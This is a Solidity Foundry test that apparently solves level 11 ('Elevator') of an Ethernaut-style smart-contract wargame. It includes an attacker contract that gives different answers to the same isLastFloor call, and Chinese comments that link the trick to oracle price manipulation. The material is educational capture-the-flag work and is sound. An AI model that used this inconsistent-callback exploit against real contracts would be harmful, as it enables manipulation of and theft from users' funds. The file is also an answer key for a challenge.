// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";
import {ElevatorFactory} from "../src/levels/ElevatorFactory.sol";
import {Elevator} from "../src/levels/Elevator.sol";

// "翻脸楼"：同一个函数、同一个参数，两次调用返回不同值
contract ElevatorAttacker {
    Elevator public target;
    bool public flipped;

    constructor(Elevator _target) {
        target = _target;
    }

    function isLastFloor(uint256) external returns (bool) {
        bool ret = flipped; // 返回翻转前的值：第1次 false，第2次 true
        flipped = !flipped;
        return ret;
    }

    function attack() public {
        target.goTo(1); // 楼层任意
    }
}

// Level 11: Elevator
// 接口是承诺不是保证：同一外部函数调用两次并假设一致 = 经典 bug
// 现实映射：预言机价格读两次假设一致 → 价格操纵
contract Level11_Elevator_Test is Test {
    address public player = makeAddr("player");
    ElevatorFactory public factory;
    Elevator public instance;

    function setUp() public {
        factory = new ElevatorFactory();
        instance = Elevator(factory.createInstance(player));
        assertFalse(instance.top(), "elevator should start at bottom");
    }

    function test_Solve() public {
        ElevatorAttacker attacker = new ElevatorAttacker(instance);
        attacker.attack();

        assertTrue(instance.top(), "elevator not at top");
        assertTrue(
            factory.validateInstance(payable(address(instance)), player),
            "level 11 not cleared"
        );
    }
}
